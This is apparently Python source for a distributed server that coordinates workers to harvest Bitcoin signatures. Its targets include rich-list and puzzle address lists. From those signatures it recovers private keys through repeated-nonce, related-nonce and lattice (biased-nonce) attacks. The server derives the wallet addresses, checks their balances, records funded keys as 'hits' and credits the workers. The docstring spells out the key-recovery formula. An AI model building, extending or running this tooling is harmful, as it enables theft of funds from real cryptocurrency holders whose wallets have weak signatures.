"""Nonce-reuse pool server (JSON-lines over TCP) -- pool 4.

Workers are assigned batches of ADDRESSES; they pull each address's tx
history from a public Esplora API, extract every (pubkey, r, s, z)
signature, and ship the records back. The server stores them, groups by
pubkey, and whenever the same r appears twice under one pubkey it
recovers the private key algebraically:

    k = (z1 - z2) / (s1 - s2)   (mod n)
    d = (s1*k - z1) / r         (mod n)

A recovered key is verified against the pubkey and its balance checked
server-side -- workers can't fake hits.

Protocol (one JSON object per line):

  -> {"op":"hello","worker":"<payout-address-or-id>"}
  <- {"op":"hello_ok"}
  -> {"op":"sources"}
  <- {"op":"sources","items":[{name,addrs_total,addrs_scanned,pct,
                              enabled}]}
  -> {"op":"work","source":"nonce-rich1000"}
  <- {"op":"assignment","source","start","end","addrs":[...]}
     or {"op":"exhausted","source":...}
  -> {"op":"sigs","records":[{pubkey,r,s,z,txid,vin,addr}, ...]}
  <- {"op":"sigs_ok","inserted":K,"dup_groups":G}
  -> {"op":"unit_done","source","start","end","addrs":N,"sigs":M}
  <- {"op":"credited","units":N}
  -> {"op":"stats"} / {"op":"ping"}
  <- {"op":"hit_notice","address","amount_sats"}   (broadcast, no key)
"""

import asyncio
import json
import time
from collections import deque

from . import crypto
from .ledger import SqliteLedger  # noqa: F401  (type clarity only)
from .scanserver import p2pkh_addresses, hash160
from .sources import SourceRegistry

_BECH32_CHARSET = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"


def _bech32_polymod(values):
    chk = 1
    for v in values:
        top = chk >> 25
        chk = ((chk & 0x1FFFFFF) << 5) ^ v
        for i, g in enumerate((0x3B6A57B2, 0x26508E6D, 0x1EA119FA,
                               0x3D4233DD, 0x2A1462B3)):
            if (top >> i) & 1:
                chk ^= g
    return chk


def _bech32_hrp_expand(hrp):
    return [ord(c) >> 5 for c in hrp] + [0] + \
           [ord(c) & 31 for c in hrp]


def bech32_encode(hrp: str, witver: int, program: bytes,
                  bech32m: bool = False) -> str:
    """BIP173/350 encode (bech32m=True for v1+ witness programs)."""
    data = [witver]
    acc, bits = 0, 0
    for b in program:
        acc = (acc << 8) | b
        bits += 8
        while bits >= 5:
            bits -= 5
            data.append((acc >> bits) & 31)
    if bits:
        data.append((acc << (5 - bits)) & 31)
    values = _bech32_hrp_expand(hrp) + data
    polymod = _bech32_polymod(values + [0] * 6) ^ (
        0x2BC830A3 if bech32m else 1)
    checksum = [(polymod >> 5 * (5 - i)) & 31 for i in range(6)]
    return hrp + "1" + "".join(_BECH32_CHARSET[d] for d in data + checksum)


def p2wpkh_addresses(privkey_int: int):
    """P2WPKH (bc1q) addresses for compressed + uncompressed pubkeys."""
    from coincurve import PrivateKey
    pk = PrivateKey((privkey_int % crypto.N).to_bytes(32, "big")).public_key
    return [bech32_encode("bc", 0, hash160(pk.format(compressed=c)))
            for c in (True, False)]


def p2tr_address(xonly_hex: str) -> str:
    """P2TR (bc1p...) address from a 32-byte x-only pubkey hex."""
    return bech32_encode("bc", 1, bytes.fromhex(xonly_hex), bech32m=True)


class NonceWorker:
    __slots__ = ("reader", "writer", "name", "last", "last_source")

    def __init__(self, reader, writer):
        self.reader = reader
        self.writer = writer
        self.name = None
        self.last = time.time()
        self.last_source = None

    async def send(self, obj: dict):
        self.writer.write((json.dumps(obj) + "\n").encode())
        await self.writer.drain()


class NonceSources:
    """Address-list sources backed by SourceRegistry index coverage.

    nonce_sources.json: {"sources": {"nonce-<name>": {"file": "...",
    "json": "values"?}}}. .txt files = one address per line; .json with
    "json":"values" uses the dict's values (puzzle_addresses.json),
    otherwise a JSON list is used."""

    def __init__(self, path: str = "nonce_sources.json",
                 base_dir: str | None = None):
        import os
        self.base_dir = base_dir or os.path.dirname(
            os.path.abspath(path)) or "."
        self._lists = {}            # name -> [addresses] (None = blocks)
        self._units = {}            # name -> optional unit override
        self._mempool = set()       # names that poll mempool.space
        self.registry = SourceRegistry.__new__(SourceRegistry)
        self.registry.sources = {}
        specs = {}
        if os.path.exists(path):
            with open(path) as f:
                specs = json.load(f).get("sources", {})
        if not specs:
            # sensible defaults if the file is missing/empty
            specs = {
                "nonce-puzzle": {"file": "puzzle_addresses.json",
                                 "json": "values"},
                "nonce-rich1000": {"file": "rich1000_addrs.txt"},
                "nonce-rich5000": {"file": "rich5000_addrs.txt"},
                "nonce-rich10000": {"file": "rich10000_addrs.txt"},
            }
        for name, spec in specs.items():
            if spec.get("type") == "mempool":
                # live mempool watcher: each unit = one poll cycle of
                # recent unconfirmed txs. Sentinel range never exhausts.
                self._lists[name] = None
                self._mempool.add(name)
                self._units[name] = int(spec.get("unit", 1))
                self.registry.add_source(
                    name, "mempool", [["0", str(1 << 40)]])
                continue
            if spec.get("type") == "blocks":
                # block-height range source. Default = last ~30k blocks
                # (~200 days) ending at the current tip. "archival"
                # sources sweep old history instead: [from, tip-skip).
                tip = self._tip_height()
                if spec.get("archival"):
                    lo = int(spec.get("from", 1))
                    hi = max(lo, tip - int(spec.get("skip", 30000)))
                else:
                    lo = max(1, tip - int(spec.get("back", 30000)))
                    hi = tip
                self._lists[name] = None      # blocks mode: no addr list
                self._units[name] = int(spec.get("unit", 2))
                self.registry.add_source(
                    name, spec.get("file", "blocks"),
                    [[str(lo), str(hi)]])
                continue
            addrs = self._load_list(spec)
            if not addrs:
                continue
            self._lists[name] = addrs
            self._units[name] = int(spec.get("unit", 0)) or None
            self.registry.add_source(name, spec.get("file", ""),
                                     [["0", str(len(addrs))]])

    def unit(self, name: str):
        return self._units.get(name) or 0

    @staticmethod
    def _tip_height(fallback: int = 920000, timeout: float = 15.0):
        """Current tip via Esplora, hard-capped -- a throttled API must
        not stall server startup (this runs inside the event loop)."""
        import concurrent.futures
        from .esplora import get_json
        ex = concurrent.futures.ThreadPoolExecutor(1)
        try:
            fut = ex.submit(get_json, "/blocks/tip/height")
            return int(fut.result(timeout=timeout))
        except Exception as e:
            print(f"[noncepool] tip lookup failed: {e}")
            return fallback
        finally:
            ex.shutdown(wait=False)

    def _load_list(self, spec: dict):
        import os
        path = spec["file"]
        if not os.path.isabs(path):
            path = os.path.join(self.base_dir, path)
        try:
            if spec.get("json") == "values":
                return [str(a) for a in json.load(open(path)).values()]
            if path.endswith(".json"):
                return [str(a) for a in json.load(open(path))]
            return [l.strip() for l in open(path, encoding="utf-8",
                                           errors="replace")
                    if l.strip() and not l.startswith("#")]
        except Exception as e:
            print(f"[noncepool] could not load {path}: {e}")
            return []

    def names(self):
        return self.registry.names()

    def addresses(self, name: str, start: int, end: int):
        return self._lists[name][start:end]

    def total(self, name: str):
        return self.registry.total_keys(name)

    def coverage(self, name: str, scanned):
        return self.registry.coverage(name, scanned)

    def next_assignment(self, name, scanned, unit, cursor=0):
        return self.registry.next_assignment(name, scanned, unit, cursor)


def _recover_related_bounded(sigs):
    """recover_related wrapper: returns (d, c) or None, never raises.
    Tightly bounded -- this runs per stored sig in a background sweep,
    so a hot pubkey must not be able to stall anything."""
    try:
        from .noncecheck import recover_related
        return recover_related(sigs[:17], max_c=128, anchor_first=True)
    except Exception:
        return None


class NoncePoolServer:
    def __init__(self, ledger, sources: NonceSources, unit_addrs: int = 25,
                 balance_fn=None, on_hit=None, pool_name: str = "nonce",
                 controls=None):
        self.ledger = ledger
        self.sources = sources
        self.pool_name = pool_name
        self.controls = controls
        self.unit_addrs = unit_addrs
        self.balance_fn = balance_fn
        self.on_hit = on_hit or (lambda *a: None)
        self._conns = set()
        self._cursors = {}
        self._scanned = {n: sorted(ledger.scanned_ranges(n))
                         for n in sources.names()}
        self._server = None
        self._checked_pairs = set()   # (pubkey,r) already recovery-tested
        self._checked_rel = set()     # (pubkey,r,s) related-nonce tested
        self._rel_queue = deque()     # pending related-nonce jobs
        self._rel_task = None         # background sweep task
        self._hnp_done = set(
            ledger.hnp_done() if hasattr(ledger, "hnp_done") else set())
        self._hnp_inflight = {}       # pubkey -> assignment timestamp
        # cluster counts are a full-table GROUP BY -- too slow for the
        # event loop, so cache for 120s and refresh via executor only
        self._hnp_cache = {"ts": 0.0, "rows": []}

    async def start(self, host="0.0.0.0", port=17412):
        # sig batches can be MBs of JSON per line -- raise the stream limit
        self._server = await asyncio.start_server(
            self._handle, host, port, limit=64 * 1024 * 1024)
        return self._server

    # -- connection loop ---------------------------------------------------------

    async def _handle(self, reader, writer):
        w = NonceWorker(reader, writer)
        self._conns.add(w)
        try:
            while True:
                line = await reader.readline()
                if not line:
                    break
                w.last = time.time()
                try:
                    msg = json.loads(line)
                except Exception:
                    await w.send({"op": "error", "why": "bad json"})
                    continue
                await self._dispatch(w, msg)
        except (asyncio.IncompleteReadError, ConnectionResetError,
                BrokenPipeError):
            pass
        finally:
            self._conns.discard(w)
            try:
                writer.close()
                await writer.wait_closed()
            except Exception:
                pass

    async def _dispatch(self, w: NonceWorker, msg: dict):
        op = msg.get("op")
        if op == "hello":
            name = str(msg.get("worker", "")).strip()
            if not name:
                await w.send({"op": "error", "why": "empty worker"})
                return
            w.name = name
            self.ledger.register_worker(self.pool_name, name)
            await w.send({"op": "hello_ok", "worker": name})
        elif w.name is None:
            await w.send({"op": "error", "why": "auth first"})
        elif op == "sources":
            await self._hnp_refresh()
            await w.send({"op": "sources",
                          "items": self._source_status()})
        elif op == "work":
            await self._assign(w, msg.get("source", ""))
        elif op == "sigs":
            await self._sigs(w, msg)
        elif op == "hnp_result":
            await self._hnp_result(w, msg)
        elif op == "unit_done":
            await self._unit_done(w, msg)
        elif op == "stats":
            row = next((r for r in
                        self.ledger.leaderboard(self.pool_name, 1000)
                        if r["worker"] == w.name), None)
            await w.send({"op": "stats", **(row or {"worker": w.name,
                                                   "units": 0, "share": 0})})
        elif op == "ping":
            await w.send({"op": "pong"})
        else:
            await w.send({"op": "error", "why": f"unknown op {op}"})

    # -- sources / assignment -----------------------------------------------------

    def _source_status(self):
        out = []
        for name in self.sources.names():
            scanned = self._scanned.get(name, [])
            done, total = self.sources.coverage(name, scanned)
            out.append({"name": name,
                        "addrs_total": total, "addrs_scanned": done,
                        "pct": (done / total * 100) if total else 0.0,
                        "enabled": (self.controls.enabled(self.pool_name, name)
                                    if self.controls else True)})
        # pool-6 lane: biased-nonce lattice clusters (pseudo-source)
        elig = self._hnp_eligible()
        hdone = len(self._hnp_done)
        htot = hdone + len(elig)
        out.append({"name": "nonce-hnp",
                    "addrs_total": htot, "addrs_scanned": hdone,
                    "pct": (hdone / htot * 100) if htot else 0.0,
                    "enabled": (self.controls.enabled("hnp", "nonce-hnp")
                                if self.controls else True)})
        return out

    # -- pool 6: biased-nonce lattice lane --------------------------------------

    HNP_MIN_SIGS = 5
    HNP_MAX_SIGS = 48
    HNP_CACHE_TTL = 120.0

    async def _hnp_refresh(self):
        """Refresh the cluster-count cache off the event loop. The
        GROUP BY over nonce_sigs is a full index scan -- seconds on a
        big table -- so it must never run inline."""
        if time.time() - self._hnp_cache["ts"] < self.HNP_CACHE_TTL:
            return
        loop = asyncio.get_event_loop()
        try:
            rows = await loop.run_in_executor(
                None, self.ledger.nonce_pubkey_counts, self.HNP_MIN_SIGS)
        except Exception:
            rows = self._hnp_cache["rows"]
        self._hnp_cache = {"ts": time.time(), "rows": rows}

    def _hnp_eligible(self):
        """Pubkey clusters worth lattice analysis, biggest first."""
        now = time.time()
        busy = {p for p, t in self._hnp_inflight.items()
                if now - t < 3600}
        skip = self._hnp_done | busy
        return [(pub, c) for pub, c in self._hnp_cache["rows"]
                if len(pub) != 64 and pub not in skip]

    async def _assign_hnp(self, w: NonceWorker):
        if self.controls and not self.controls.enabled("hnp", "nonce-hnp"):
            await w.send({"op": "exhausted", "source": "nonce-hnp",
                          "disabled": True})
            return
        await self._hnp_refresh()
        elig = self._hnp_eligible()
        if not elig:
            await w.send({"op": "exhausted", "source": "nonce-hnp"})
            return
        pub, _cnt = elig[0]
        loop = asyncio.get_event_loop()
        rows = await loop.run_in_executor(
            None, self.ledger.nonce_pubkey_sigs, pub, self.HNP_MAX_SIGS)
        sigs = [{"r": r, "s": s, "z": z}
                for _p, r, s, z, _t, _v, _a, _w in rows]
        self._hnp_inflight[pub] = time.time()
        w.last_source = "nonce-hnp"
        await w.send({"op": "assignment", "source": "nonce-hnp",
                      "mode": "hnp", "pubkey": pub, "sigs": sigs,
                      "unit_addrs": 1})

    async def _hnp_result(self, w: NonceWorker, msg: dict):
        pub = str(msg.get("pubkey") or "")
        priv = msg.get("privkey")
        self._hnp_inflight.pop(pub, None)
        if pub:
            self._hnp_done.add(pub)
        d = None
        if priv:
            try:
                d = int(str(priv), 16)
            except (TypeError, ValueError):
                d = None
        # server-side verification: privkey must reproduce the pubkey
        ok = False
        if d is not None and len(pub) in (66, 130):
            try:
                from .hnp import verify_d
                ok = verify_d(d, pub)
            except Exception:
                ok = False
        try:
            self.ledger.hnp_mark(pub, w.name,
                                 f"{d:064x}" if ok else None)
        except Exception:
            pass
        self.ledger.register_worker("hnp", w.name)
        self.ledger.credit("hnp", w.name, 1)
        self.ledger.event("hnp", w.name, "hnp_unit",
                          f"{pub[:16]} sigs={msg.get('sigs', 0)}"
                          f" bound={msg.get('bound')}"
                          f"{' HIT' if ok else ''}")
        if ok:
            await self._credit_recovery(d, pub, "hnp", "hnp-lattice",
                                        pool="hnp")
        await w.send({"op": "hnp_ok", "units": 1})

    async def _assign(self, w: NonceWorker, source: str):
        if source == "nonce-hnp":
            await self._assign_hnp(w)
            return
        if source not in self.sources.registry.sources:
            await w.send({"op": "error", "why": "unknown source"})
            return
        if self.controls and not self.controls.enabled(self.pool_name, source):
            await w.send({"op": "exhausted", "source": source,
                          "disabled": True})
            return
        unit = self.sources.unit(source) or self.unit_addrs
        cur = self._cursors.get(source, 0)
        self._cursors[source] = cur + unit
        gap = self.sources.next_assignment(
            source, self._scanned.get(source, []), unit, cursor=cur)
        if gap is None:
            done, total = self.sources.coverage(
                source, self._scanned.get(source, []))
            if self.controls and total and done >= total:
                self.controls.set(self.pool_name, source, False)
                print(f"[archive] {self.pool_name}:{source} done "
                      f"({done:,}/{total:,} addrs)")
            await w.send({"op": "exhausted", "source": source})
            return
        start, end = gap
        w.last_source = source
        spec = self.sources.registry.sources[source]
        is_blocks = self.sources._lists.get(source) is None
        is_mempool = source in getattr(self.sources, "_mempool", set())
        msg = {"op": "assignment", "source": source,
               "start": start, "end": end}
        if is_mempool:
            msg["mode"] = "mempool"
        elif is_blocks:
            msg["mode"] = "blocks"
            msg["heights"] = list(range(start, end))
        else:
            msg["addrs"] = self.sources.addresses(source, start, end)
        await w.send(msg)

    async def _unit_done(self, w: NonceWorker, msg: dict):
        try:
            start = int(msg["start"]); end = int(msg["end"])
        except Exception:
            await w.send({"op": "error", "why": "bad unit_done"})
            return
        if end <= start or (end - start) > self.unit_addrs * 4:
            await w.send({"op": "error", "why": "bad range"})
            return
        # worker reports exactly which subranges completed ("scanned")
        # so failed fetches stay unmarked and get reassigned later
        scanned = msg.get("scanned")
        if scanned is None:
            scanned = [[start, end]]
        try:
            scanned = [(int(s), int(e)) for s, e in scanned
                       if int(e) > int(s)]
        except Exception:
            await w.send({"op": "error", "why": "bad scanned"})
            return
        if not scanned:
            # nothing completed -- still ack so the worker moves on;
            # the whole range remains unscanned for a future worker
            await w.send({"op": "credited", "units": 0})
            return
        done_items = sum(e - s for s, e in scanned)
        units = int(msg.get("units") or done_items)
        if units <= 0 or units > self.unit_addrs * 100000:
            await w.send({"op": "error", "why": "bad units"})
            return
        self.ledger.credit(self.pool_name, w.name, units)
        src = msg.get("source") or w.last_source
        if src in self.sources.registry.sources:
            for s, e in scanned:
                self.ledger.mark_scanned(src, s, e, w.name)
                self._scanned.setdefault(src, []).append((s, e))
            self._scanned[src].sort()
        self.ledger.event(self.pool_name, w.name, "unit_done",
                          f"{src} [{start},{end}) sigs={msg.get('sigs', 0)}")
        await w.send({"op": "credited", "units": units})

    # -- signature ingest + dup-r recovery ----------------------------------------

    @staticmethod
    def _valid_rec(rec: dict) -> bool:
        try:
            int(rec["pubkey"], 16)
            int(rec["r"], 16); int(rec["s"], 16)
            if rec.get("z"):
                int(rec["z"], 16)
            # 64-hex pubkey = schnorr x-only (P2TR); 66/130 = ECDSA
            return len(rec["pubkey"]) in (64, 66, 130)
        except Exception:
            return False

    async def _sigs(self, w: NonceWorker, msg: dict):
        recs = msg.get("records") or []
        if not isinstance(recs, list) or len(recs) > 20000:
            await w.send({"op": "error", "why": "bad sigs batch"})
            return
        clean = []
        for rec in recs:
            if not isinstance(rec, dict) or not self._valid_rec(rec):
                continue
            rec = dict(rec)
            rec["worker"] = w.name
            clean.append(rec)
        inserted = await asyncio.get_event_loop().run_in_executor(
            None, self.ledger.add_nonce_sigs, clean)
        loop = asyncio.get_event_loop()
        # dup-r check on the pairs this batch touched
        pairs = {(r["pubkey"], r["r"]) for r in clean}
        groups = 0
        for pub, r in pairs:
            rows = await loop.run_in_executor(
                None, self.ledger.nonce_group, pub, r)
            if len(rows) >= 2 and (pub, r) not in self._checked_pairs:
                self._checked_pairs.add((pub, r))
                groups += 1
                await self._try_recover(pub, r, rows)
        # related-nonce check (k_b = k_a +/- c): enqueue for the
        # background sweep -- a big sig batch must not stall sigs_ok.
        # Each (pubkey,r,s) is tested once; queue is capped so a flood
        # can't grow memory without bound.
        by_pub = {}
        for rec in clean:
            key = (rec["pubkey"], rec["r"], rec["s"])
            if key in self._checked_rel:
                continue
            self._checked_rel.add(key)
            by_pub.setdefault(rec["pubkey"], []).append(rec)
        queued = 0
        for pub, recs in by_pub.items():
            rows = await loop.run_in_executor(
                None, self.ledger.nonce_pubkey_sigs, pub)
            if len(rows) < 2:
                continue
            stored = []
            for prow, r_, s_, z_, txid, vin, addr, worker in rows:
                try:
                    stored.append({"pubkey": prow, "r": int(r_, 16),
                                   "s": int(s_, 16),
                                   "z": int(z_, 16) if z_ else None})
                except ValueError:
                    continue
            for rec in recs:
                try:
                    ns = {"pubkey": rec["pubkey"],
                          "r": int(rec["r"], 16),
                          "s": int(rec["s"], 16),
                          "z": int(rec["z"], 16)
                          if rec.get("z") else None}
                except (KeyError, ValueError):
                    continue
                cands = [s for s in stored
                         if s["r"] != ns["r"] or s["s"] != ns["s"]][:16]
                if not cands:
                    continue
                if len(self._rel_queue) < 20000:
                    self._rel_queue.append(([ns] + cands, pub))
                    queued += 1
        if queued and (self._rel_task is None
                       or self._rel_task.done()):
            self._rel_task = asyncio.ensure_future(self._rel_sweep())
        await w.send({"op": "sigs_ok", "inserted": inserted,
                      "dup_groups": groups, "rel_queued": queued})

    async def _rel_sweep(self):
        """Drains the related-nonce queue in the background. Each job is
        one new sig vs up to 16 stored sigs of the same pubkey; results
        flow through the same server-side balance-checked credit path."""
        loop = asyncio.get_event_loop()
        while self._rel_queue:
            sigs, pub = self._rel_queue.popleft()
            try:
                res = await loop.run_in_executor(
                    None, _recover_related_bounded, sigs)
            except Exception:
                res = None
            if res is not None:
                d, c = res
                try:
                    await self._credit_recovery(
                        d, pub, f"{sigs[0]['r']:064x}",
                        f"related-nonce c={c}")
                except Exception:
                    pass
            await asyncio.sleep(0)   # keep the loop responsive

    async def _try_recover(self, pubkey: str, r_hex: str, rows):
        """rows: [(pubkey,r,s,z,txid,vin,addr,worker), ...] same r."""
        from .noncecheck import recover_privkey, recover_schnorr
        schnorr = len(pubkey) == 64        # x-only pubkey -> BIP340
        sigs = []
        for pub, r, s, z, txid, vin, addr, worker in rows:
            try:
                sigs.append({"pubkey": pub, "r": int(r, 16),
                             "s": int(s, 16),
                             "z": int(z, 16) if z else None,
                             "txid": txid or ""})
            except ValueError:
                continue
        if len(sigs) < 2:
            return
        loop = asyncio.get_event_loop()
        d = await loop.run_in_executor(
            None, recover_schnorr if schnorr else recover_privkey, sigs)
        if d is None:
            self.ledger.event(self.pool_name, "server", "dup_r_no_recover",
                              f"pub={pubkey[:16]} r={r_hex[:16]}"
                              f"{' schnorr' if schnorr else ''}")
            return
        await self._credit_recovery(d, pubkey, r_hex, "dup-r")

    async def _credit_recovery(self, d: int, pubkey: str,
                               r_hex: str, kind: str, pool=None):
        """Shared tail: dedupe -> derive addrs -> balance check ->
        record_hit -> broadcast. Server-side, unforgeable."""
        pool = pool or self.pool_name
        schnorr = len(pubkey) == 64
        priv_hex = f"{d:064x}"
        if self.ledger.privkey_recorded(priv_hex):
            return
        # server derives addresses + checks balance -- unforgeable.
        # Schnorr hits also check the P2TR output the sig came from.
        addrs = p2pkh_addresses(d) + p2wpkh_addresses(d)
        if schnorr:
            try:
                addrs.append(p2tr_address(pubkey))
            except Exception:
                pass
        best_addr, best_bal = None, 0
        bal_fn = self.balance_fn
        if bal_fn is None:
            from .esplora import address_balance
            bal_fn = address_balance
        loop = asyncio.get_event_loop()
        for a in addrs:
            try:
                bal = await loop.run_in_executor(None, bal_fn, a)
            except Exception:
                continue
            if bal > best_bal:
                best_addr, best_bal = a, bal
        self.ledger.event(
            pool, "server", "nonce_recovered",
            f"{kind} pub={pubkey[:20]} bal={best_bal} addr={best_addr}")
        if not best_addr or best_bal <= 0:
            return
        hid = self.ledger.record_hit(
            pool, f"nonce:{pubkey[:16]}...", priv_hex,
            best_addr, best_bal, source=kind)
        self.on_hit(priv_hex, best_addr, best_bal, hid)
        for c in list(self._conns):
            if c.name:
                try:
                    await c.send({"op": "hit_notice",
                                  "address": best_addr,
                                  "amount_sats": best_bal})
                except Exception:
                    pass
        print(f"[noncepool] HIT {best_addr} {best_bal} sats "
              f"({kind}, found_key #{hid})")
